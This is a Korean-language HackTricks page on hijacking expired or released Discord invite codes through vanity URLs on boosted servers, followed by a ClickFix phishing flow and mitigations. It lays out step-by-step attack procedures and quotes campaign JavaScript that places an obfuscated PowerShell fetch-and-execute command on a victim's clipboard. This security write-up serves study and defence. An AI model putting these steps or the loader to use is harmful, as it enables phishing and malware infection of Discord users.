# <span class="translation-source-anchor" id="discord-invite-hijacking"></span>Discord 초대 링크 탈취

{{#include ../../banners/hacktricks-training.md}}

Discord 초대 링크 탈취는 사용자 지정 초대 링크의 재사용 규칙을 악용합니다. 만료된 임시 초대 코드나, 소문자와 숫자만으로 이루어진 삭제된 영구 초대 코드를 레벨 3 부스트 서버의 사용자 지정 초대 링크로 등록할 수 있습니다. 원래 서버가 레벨 3 부스트를 잃으면 사용자 지정 초대 링크도 다시 사용할 수 있게 됩니다. 대문자가 포함된 임시 초대의 경우, 일반 초대가 계속 유효한 동안 공격자가 소문자로 된 사용자 지정 링크를 미리 등록할 수 있지만, 해당 초대가 만료된 후에야 리디렉션이 시작됩니다.<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="invite-types-and-hijack-risk"></span>초대 유형 및 탈취 위험

관찰된 위험은 초대 유형에 따라 다릅니다.<sup>[[1]](#references)[[2]](#references)</sup>

| 초대 유형           | 탈취 가능 여부 | 조건 / 설명                                                                                       |
|-----------------------|-------------|------------------------------------------------------------------------------------------------------------|
| 임시 초대 링크 | ✅          | 만료되면 코드가 다시 사용 가능해지며, 부스트 서버에서 사용자 지정 URL로 재등록할 수 있습니다. |
| 영구 초대 링크 | ⚠️          | 삭제된 경우, 소문자와 숫자만으로 이루어진 코드는 다시 사용 가능해질 수 있습니다.        |
| 사용자 지정 초대 링크    | ✅          | 원래 서버가 레벨 3 부스트를 잃으면 해당 사용자 지정 초대 링크를 새로 등록할 수 있게 됩니다.    |

## <span class="translation-source-anchor" id="exploitation-steps"></span>악용 단계

1. 정찰
   - 공개 출처(포럼, 소셜 미디어, 텔레그램 채널)에서 `discord.gg/{code}` 또는 `discord.com/invite/{code}` 패턴과 일치하는 초대 링크를 모니터링합니다.<sup>[[1]](#references)</sup>
   - 관심 있는 초대 코드(임시 또는 사용자 지정)를 수집합니다.<sup>[[1]](#references)</sup>
2. 사전 등록
   - 레벨 3 부스트 권한이 있는 Discord 서버를 만들거나 기존 서버를 사용합니다.<sup>[[1]](#references)[[2]](#references)</sup>
   - **서버 설정 → 사용자 지정 URL**에서 대상 초대 코드를 지정해 봅니다. 수락되면 해당 코드는 악성 서버에 선점됩니다.<sup>[[1]](#references)</sup>
3. 탈취 활성화
   - 임시 초대의 경우, 원래 초대가 만료될 때까지 기다립니다(또는 출처 서버를 관리할 수 있다면 초대를 직접 삭제합니다).<sup>[[1]](#references)</sup>
   - 대문자가 포함된 코드의 경우 소문자 버전을 즉시 선점할 수 있지만, 리디렉션은 만료된 후에만 활성화됩니다.<sup>[[1]](#references)</sup>
4. 은밀한 리디렉션
   - 하이재킹이 활성화되면 기존 링크를 방문하는 사용자는 공격자가 제어하는 서버로 자연스럽게 이동됩니다.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="phishing-flow-via-discord-server"></span>Discord 서버를 통한 피싱 진행 과정

1. 서버 채널을 제한하여 **#verify** 채널만 보이도록 합니다.<sup>[[1]](#references)</sup>
2. 봇(예: **Safeguard#0786**)을 배포해 새 사용자에게 OAuth2를 통해 인증하도록 안내합니다.<sup>[[1]](#references)</sup>
3. 봇은 CAPTCHA 또는 인증 단계인 것처럼 위장해 사용자를 피싱 사이트(예: `captchaguard.me`)로 리디렉션합니다.<sup>[[1]](#references)</sup>
4. **ClickFix** UX 기법을 적용합니다:<sup>[[1]](#references)</sup>
   - 작동하지 않는 CAPTCHA 메시지를 표시합니다.
   - 사용자에게 **Win+R** 대화상자를 열고, 미리 입력된 PowerShell 명령을 붙여 넣은 다음 Enter 키를 누르도록 안내합니다.

### <span class="translation-source-anchor" id="clickfix-clipboard-injection-example"></span>ClickFix 클립보드 삽입 예시

이 캠페인은 JavaScript를 사용해 악성 PowerShell 명령을 클립보드에 복사했습니다:<sup>[[1]](#references)</sup>

```javascript
// Copy malicious PowerShell command to clipboard
const cmd = `powershell -NoExit -Command "$r='NJjeywEMXp3L3Fmcv02bj5ibpJWZ0NXYw9yL6MHc0RHa';` +
            `$u=($r[-1..-($r.Length)]-join '');` +
            `$url=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($u));` +
            `iex (iwr -Uri $url)"`;
navigator.clipboard.writeText(cmd);
```

이 방식은 파일을 직접 다운로드하지 않고 익숙한 UI 요소를 활용해 사용자의 의심을 줄입니다.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="mitigations"></span>완화 방법

- 영구 초대 링크를 우선 사용하고 코드에 대문자가 하나 이상 포함되도록 합니다. 삭제된 영구 코드 중 대문자가 포함된 코드는 사용자 지정 링크로 재사용할 수 없습니다.<sup>[[1]](#references)</sup>
- 초대 코드를 정기적으로 교체하고 이전 링크를 폐기합니다.
- Discord 서버 부스트 상태와 사용자 지정 URL 선점 여부를 모니터링합니다.<sup>[[1]](#references)[[2]](#references)</sup>
- 사용자에게 서버의 진위를 확인하고 클립보드에서 붙여 넣은 명령을 실행하지 않도록 교육합니다.

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [신뢰에서 위협으로: 다단계 악성코드 유포에 악용된 Discord 초대 링크](https://research.checkpoint.com/2025/from-trust-to-threat-hijacked-discord-invites-used-for-multi-stage-malware-delivery/)
- [2] [사용자 지정 초대 링크 – Discord 지원](https://support.discord.com/hc/en-us/articles/115001542132-Custom-Invite-Link)

{{#include ../../banners/hacktricks-training.md}}
